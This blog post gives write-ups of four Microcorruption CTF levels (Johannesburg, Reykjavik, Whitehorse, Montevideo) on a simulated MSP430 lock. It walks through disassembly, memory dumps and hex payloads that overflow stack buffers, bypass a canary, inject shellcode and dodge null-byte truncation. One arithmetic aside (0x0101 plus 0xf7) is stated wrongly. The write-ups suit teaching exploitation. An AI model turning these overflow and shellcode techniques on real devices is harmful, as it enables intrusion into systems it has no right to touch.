Writeups of some Microcorruption CTF challenges
=================================================
:date: 2022-04-08
:cover: {static}/static/map.png
:summary: Writeups of the challenges
:tags: CTF, assembly, low level
:hide_summary: True

Writeups of some of the `Microcorruption CTF challenges <https://microcorruption.com/>`__.

.. contents::

\


`Johannesburg`_
---------------
Fun fact, this is a city in South Africa. Would never have guessed given the name.

This challenge closely ressembles `Cusco`, but with an extra twist.

Like in the previous challenges, we have a `main` that simply calls the `login` function:

.. code:: assembly

  452c <login>
  452c:  3150 eeff      add	#0xffee, sp
  4530:  f140 e600 1100 mov.b	#0xe6, 0x11(sp)
  4536:  3f40 7c44      mov	#0x447c "Enter the password to continue.", r15
  453a:  b012 f845      call	#0x45f8 <puts>
  453e:  3f40 9c44      mov	#0x449c "Remember: passwords are between 8 and 16 characters.", r15
  4542:  b012 f845      call	#0x45f8 <puts>
  4546:  3e40 3f00      mov	#0x3f, r14
  454a:  3f40 0024      mov	#0x2400, r15
  454e:  b012 e845      call	#0x45e8 <getsn>
  4552:  3e40 0024      mov	#0x2400, r14
  4556:  0f41           mov	sp, r15
  4558:  b012 2446      call	#0x4624 <strcpy>
  455c:  0f41           mov	sp, r15
  455e:  b012 5244      call	#0x4452 <test_password_valid>
  4562:  0f93           tst	r15
  4564:  0524           jz	#0x4570 <login+0x44>
  4566:  b012 4644      call	#0x4446 <unlock_door>
  456a:  3f40 d144      mov	#0x44d1 "Access granted.", r15
  456e:  023c           jmp	#0x4574 <login+0x48>
  4570:  3f40 e144      mov	#0x44e1 "That password is not correct.", r15
  4574:  b012 f845      call	#0x45f8 <puts>
  4578:  f190 e600 1100 cmp.b	#0xe6, 0x11(sp)
  457e:  0624           jeq	#0x458c <login+0x60>
  4580:  3f40 ff44      mov	#0x44ff "Invalid Password Length: password too long.", r15
  4584:  b012 f845      call	#0x45f8 <puts>
  4588:  3040 3c44      br	#0x443c <__stop_progExec__>
  458c:  3150 1200      add	#0x12, sp
  4590:  3041           ret

The new additions are

- a `strcpy` call on `0x4558`
- an extra `br` instruction on `0x4588` that directly terminates the program
- a `cmp.b` instruction that compares byte 11 from the stack pointer to `0xe6`

The winning condition still seems to be to make `r15` non zero after the call to
`test_password_valid` returns. That being said, we still do not have access to
the code that validates the password (provided by an hardware `interrupt` call),
so it seem likely we must `smash the stack` like in `Cusco`.

The buffer overflow vulnerability is still present, as 63 bytes (as opposed to 
the supposedly 16 bytes length maximum mentioned in the challenge) are allocated in
register 14 on `0x4546` as input argument to the `getsn` function that loads our
input.

Using Python, we can craft a simple `pattern` payload to get a better sense of
what we might be able to overflow:

.. code:: python

 >>> print("".join([f"{x}{'Z'*3}" for x in string.ascii_lowercase]))
 >>> 'aZZZbZZZcZZZdZZZeZZZfZZZgZZZhZZZiZZZjZZZkZZZlZZZmZZZnZZZoZZZpZZZqZZZrZZZsZZZtZZZuZZZvZZZwZZZxZZZyZZZzZZZ'

Setting a breakpoint on `0x4562`, we can check to see what happens with `r15` after
we provided this input. Unfortunately it is 0, which means the jump on `0x4564`
will take us to `0x4570`, where we can notice the first interesting thing:

.. code:: assembly

  > r sp+11
     43fd:   5a5a 5a66 5a5a 5a67  ZZZfZZZg
     4405:   5a5a 5a68 5a5a 5a69  ZZZhZZZi
     440d:   5a5a 5a6a 5a5a 5a6b  ZZZjZZZk
     4415:   5a5a 5a6c 5a5a 5a6d  ZZZlZZZm

Reading the 11th byte from the stack pointer, we are actually within our payload,
which overflowed the memory allocated for the frame on the stack. This means
that we can now replace the the 17th offset from our payload (1 byte after `e`)
by `0xe6` to pass the check on `0x4578`. This actually lets us jump to
`0x458c`, where we read one byte after the location we just read, meaning we 
also have control over it. We can finally put the return address to the function
that unlocks the lock right at that offset to complete the challenge:

.. code:: assembly

  4566:  b012 4644      call	#0x4446 <unlock_door>

which is `0x4446`. Minding the endianness, we can craft the following payload:

.. code:: python

  >>> print(bytearray(b"A" * 17 + bytearray.fromhex("e64446")).hex())
  >>> 4141414141414141414141414141414141e64446

And we see the confirmation of success

::
  
  Our operatives are entering the building.
  Go back to the world map to see what new warehouses they find.
  The CPU completed in 6311 cycles.

`Reykjavik`_
------------

At a glance, this challenge is pretty different from the previous ones.
Namely, most of the gathering the user input and validating it logic seems to
happen in a memory location which doesn't belong to a function, essentially
hiding it from us.

.. code:: assembly

  4438 <main>
  4438:  3e40 2045      mov	#0x4520, r14
  443c:  0f4e           mov	r14, r15
  443e:  3e40 f800      mov	#0xf8, r14
  4442:  3f40 0024      mov	#0x2400, r15
  4446:  b012 8644      call	#0x4486 <enc>
  444a:  b012 0024      call	#0x2400
  444e:  0f43           clr	r15

Setting a breakpoint on the `call #0x2400` instruction, we can see that the
"hidden" instructions there:

.. code:: assembly

  > r 2400
     2400:   0b12 0412 0441 2452  .....A$R
     2408:   3150 e0ff 3b40 2045  1P..;@ E
     2410:   073c 1b53 8f11 0f12  .<.S....
     2418:   0312 b012 6424 2152  ....d$!R

Hitting `continue`, we can resume right after having provided an input. Looking
at the stack pointer, we can see where our input is stored in memory (I passed
`abcdefghi`):

.. code:: assembly

  > r sp
     43da:   6162 6364 6566 6768  abcdefgh
     43e2:   6900 0000 0000 0000  i.......
     43ea:   0000 0000 0000 0000  ........
     43f2:   0000 0000 0000 0000  ........

Inspecting the registers, we can notice that `r4` is at `0x43fe`, which is
suspiciously close to the input buffer and might be vulnerable to an overflow.
However we do not know if that's the case since those instructions are hidden
in the aforementioned memory location starting at `0x2400`.

Stepping some more, we can observe the instruction pointer to see what happens
with our input:

.. code:: assembly

  b490 428f dcff
  cmp #0x8f42, -0x24(r4)

`r4-0x24` is rigth at the beginning of our input buffer:

.. code:: assembly

  > r r4-24
     43da:   6162 6364 6566 6768  abcdefgh
     43e2:   6900 0000 0000 0000  i.......
     43ea:   0000 0000 0000 0000  ........
     43f2:   0000 0000 0000 0000  ........

We got our first nugget of information and obviously we would fail the `cmp`
this time. Let's see what happens.

.. code:: assembly

  0520
  jnz $+0xc

Here `$` means the current instruction pointer, so we'd jump to `0x245a`, still
in the hidden intructions. Next instruction increments the stack pointer by 20

.. code:: assembly

  > r sp+20
     43fa:   0000 0000 4e44 3140  ....ND1@
     4402:   0044 1542 5c01 75f3  .D.B\.u.
     440a:   35d0 085a 3f40 7c00  5..Z?@|.
     4412:   0f93 0724 8245 5c01  ...$.E\.

This instruction is also pretty close to our input buffer for that stack frame,
which starts at `0x43da`. Finally the program terminates after we execute a few
more steps.

So far we've learned two things:
1. we can access a whole different branch by passing the `cmp` instruction
2. we might be able to overflow the buffer to reach `0x43fa`

However we still don't know how to win the challenge.

Let's first rerun the program to test hypothesis #2. Reusing the same `pattern`
as before

.. code:: python

  "".join([f"{x}{'Z'*3}" for x in string.ascii_lowercase])

which will fail the `cmp` instruction as well. Reading the memory from the
stack pointer:

.. code:: assembly

  > r sp 50
     43d0:   0100 4424 0200 da43  ..D$...C
     43d8:   1f00 615a 5a5a 625a  ..aZZZbZ
     43e0:   5a5a 635a 5a5a 645a  ZZcZZZdZ
     43e8:   5a5a 655a 5a5a 665a  ZZeZZZfZ
     43f0:   5a5a 675a 5a5a 685a  ZZgZZZhZ
     43f8:   5a00 0000 0000 4e44  Z.....ND
     4400:   3140 0044 1542 5c01  1@.D.B\.
     4408:   75f3 35d0 085a 3f40  u.5..Z?@
     4410:   7c00 0f93 0724 8245  |....$.E
     4418:   5c01 2f83 9f4f 3845  \./..O8E
     4420:   0024 f923 3f40 0001  .$.#?@.

We see that our buffer ends short of `0x43fa`. We can also infer the length of
the input buffer, which is 2 bytes after `h`, so 30. Lets resend our input
but with `0x8f42` (minding the endianness) at the beginning instead,
where `x` is our previous payload

.. code:: python

 >>> print((bytearray.fromhex("428f") + x.encode()).hex())
 >>> '428f615a5a5a625a5a5a635a5a5a645a5a5a655a5a5a665a5a5a675a5a5a685a5a5a695a5a5a6a5a5a5a6b5a5a5a6c5a5a5a6d5a5a5a6e5a5a5a6f5a5a5a705a5a5a715a5a5a725a5a5a735a5a5a745a5a5a755a5a5a765a5a5a775a5a5a785a5a5a795a5a5a7a5a5a5a'

We now access the other hidden branch... and it just unlocks it

::

  Our operatives are entering the building.
  Go back to the world map to see what new warehouses they find.
  The CPU completed in 22714 cycles.

Again, it seems like not being bogged down in the details (e.g. the `enc` function)
pays off.

`Whitehorse`_
-------------

This level closely resembles Johannesburg, but with the notable difference of
containing no `unlock_door` function. Again, `main` calls a single `login` function
where we see a new `conditional_unlock_door` function

.. code:: assembly

  44f4 <login>
  44f4:  3150 f0ff      add	#0xfff0, sp
  44f8:  3f40 7044      mov	#0x4470 "Enter the password to continue.", r15
  44fc:  b012 9645      call	#0x4596 <puts>
  4500:  3f40 9044      mov	#0x4490 "Remember: passwords are between 8 and 16 characters.", r15
  4504:  b012 9645      call	#0x4596 <puts>
  4508:  3e40 3000      mov	#0x30, r14
  450c:  0f41           mov	sp, r15
  450e:  b012 8645      call	#0x4586 <getsn>
  4512:  0f41           mov	sp, r15
  4514:  b012 4644      call	#0x4446 <conditional_unlock_door>
  4518:  0f93           tst	r15
  451a:  0324           jz	#0x4522 <login+0x2e>
  451c:  3f40 c544      mov	#0x44c5 "Access granted.", r15
  4520:  023c           jmp	#0x4526 <login+0x32>
  4522:  3f40 d544      mov	#0x44d5 "That password is not correct.", r15
  4526:  b012 9645      call	#0x4596 <puts>
  452a:  3150 1000      add	#0x10, sp
  452e:  3041           ret

Right away we notice that we have a 30 bytes input buffer from `0x4508` and that
the same exploit from the jump in the stack pointer right before the end of
`login` might be usable. Sending a `pattern` payload confirms it (from `0x452a`):

.. code:: assembly

  > r sp+10
     40b2:   655a 5a5a 665a 5a5a  eZZZfZZZ
     40ba:   675a 5a5a 685a 5a5a  gZZZhZZZ
     40c2:   695a 5a5a 6a5a 5a5a  iZZZjZZZ
     40ca:   6b5a 5a5a 6c5a 5a5a  kZZZlZZZ

So it's clear we can manipulate the instruction pointer when `login` returns,
but now the question becomes to where? Previously we could jump to an existing
memory location which would unlock the door, but now this is unavailable.

However, we still have access to the `INT` function, which unlocks the door if
provided the argument `0x7f` as we could see in previous challenges.

It seems like we now have to make the instruction pointer point to some CPU
instructions we crafted ourselves rather than a simple memory location!

Looking at instructions from `conditional_unlock_door`, we can gather the pieces
we need:

.. code:: assembly

  445c:  3012 7e00      push	#0x7e
  4460:  b012 3245      call	#0x4532 <INT>

we can see that the `opcode` for `call` is `b012` and that the opcode for `push`. 
is `3012`.

To summarize, the plan is to

1. Store a memory location at index 16 of the input buffer (`eZZZ`)
2. That memory location should point to somewhere in the input buffer itself where
   we stored CPU instructions to load `0x7f` on the stack and then call `INT`

So given the memory location must be at `0x40b2`, we can point right after those
2 bytes to `0x40b4` (minding the endianness) and insert `3012 7f00 b012 3245`,
which would be "call `INT` with `0x7f`.

.. code:: python

 >>> print((b"A"*16 + bytearray.fromhex("b440 3012 7f00 b012 3245")).hex())
 >>> '41414141414141414141414141414141b44030127f00b0123245'

 Re-running with this payload and stepping when the function returns, we can
 see that it seems to work!

.. code:: assembly

  > r pc
     40b4:   3012 7f00 b012 3245  0....2E
     40bc:   0000 0000 0000 0000  ........
     40c4:   0000 0000 0000 0000  ........
     40cc:   0000 0000 0000 0000  ........

and we can see the CPU processing the instruction we injected

.. code:: assembly

  3012 7f00
  push #0x7f

Stepping once more, we can see the instruction worked

.. code:: assembly

  > r sp
     40b2:   7f00 3012 7f00 b012  .0....
     40ba:   3245 0000 0000 0000  2E......
     40c2:   0000 0000 0000 0000  ........
     40ca:   0000 0000 0000 0000  ........

and we can see the stack grew over the `0x40b4` location we injected in our buffer.

Now, moment of truth:

::

  Our operatives are entering the building.
  Go back to the world map to see what new warehouses they find.
  The CPU completed in 5178 cycles.

Let's GO! 

`Montevideo`_
-------------
That stuff is fun.

Again, the challenge has a similar look. Right off the bat, I noticed the addition
of the `strcpy` call into the `login` function:

.. code:: assembly

  451a:  b012 dc45      call	#0x45dc <strcpy>

This already got me thinking, maybe we can exploit the null delimiter in this 
challenge. The rest of the `login` function seemed mostly the same as `Whitehorse`,
so I decided to just try the solution from that problem (after tweaking the addresses).


And there we have it, our buffer gets truncated after the null bytes (`0x00`).

We can make a quick validation by sending a dummy `0x41411000104141`. I tried
passing non-ASCII bytes (`0x10` s) just in case more involved filtering was going on.

Rigth after the prompt, we can read `0x2400` and see our input perfectly:

.. code:: assembly

  > r 2400
     2400:   4141 1000 1041 4100  AA...AA.
     2408:   0000 0000 0000 0000  ........
     2410:   0000 0000 0000 0000  ........
     2418:   0000 0000 0000 0000  ........

Stopping right before the `sp+10` instruction at the end of `login`, we can
see that not only is our input truncated by the copy, our initial buffer is
also flushed (presumably by the newly added `memset`).

.. code:: assembly
       
  > r 2400
     2400:   0000 0000 0000 0000  ........
     2408:   0000 0000 0000 0000  ........
     2410:   0000 0000 0000 0000  ........
     2418:   0000 0000 0000 0000  ........

  > r sp
     43ee:   4141 1000 0000 0000  AA......
     43f6:   0000 0000 0000 0000  ........
     43fe:   3c44 3140 0044 1542  <D1@.D.B
     4406:   5c01 75f3 35d0 085a  \.u.5..Z

After spending a couple minutes thinking of ways to pass our unlocking payload
(which will invariably contain a null byte since we must pass `0x007f` to the
`INT` function), I couldn't figure out a way. Maybe it's possible by somehow
having it at the end, but I couldn't see how we could chain the instructions we
need for the door to unlock.

So I had another idea, what if instead we reuse the same instruction injection
technique, but to call `getsn`, the function that prompts us to pass the initial buffer.

That way, we could pass null bytes while also preventing `memset` from being called.

Being extra careful not passing any null bytes to our initial buffer (requires
padding, changing the buffer size and address of the subsequent `getsn` call),
we get something that looks like this:

.. code:: python

  >>> print((b"A"*16 + bytearray.fromhex("0244 4141 3e40 1010 3f40 2024 b012 a045 b012 2024")).hex())
  >>> '41414141414141414141414141414141024441413e4010103f402024b012a045b0122024'

where `0x4402` is the injected `pc` address, the 3 following instructions where
ripped off from `login` to call `getsn` (see below) and finally we set a call
to the next buffer we'll pass.

.. code:: assembly

  4508:  3e40 3000      mov	#0x30, r14
  450c:  3f40 0024      mov	#0x2400, r15
  4510:  b012 a045      call	#0x45a0 <getsn>

Reusing our unlock payload but with a tweaked address:

.. code:: python

  >>> print(bytearray.fromhex("3012 7f00 b012 4c45").hex())
  >>> '30127f00b0124c45'

It works!

::

  Our operatives are entering the building.
  Go back to the world map to see what new warehouses they find.
  The CPU completed in 6924 cycles.


I honestly doubt this was the intended way to solve the challenge, but it seems
to work just fine.

**NOTE:** I was right; a much simpler solution is to just use some arithmetic
operations to compute `0x7f` and store it on a register such that no null bytes
are involved.

For instance, `0x0101` is the smallest number we can represent in hex without
null bytes (also part of my previous solution). We can add `0xf7` to it which
gives `0x0180`. Now we can't use the `add` instruction since we'd need to pass
`0xf7`, but we can use `sub`:

.. code:: assembly
     
  mov #0x0180, r15
  sub #0x0101, r15
  push r15

This is a much more elegant solution!
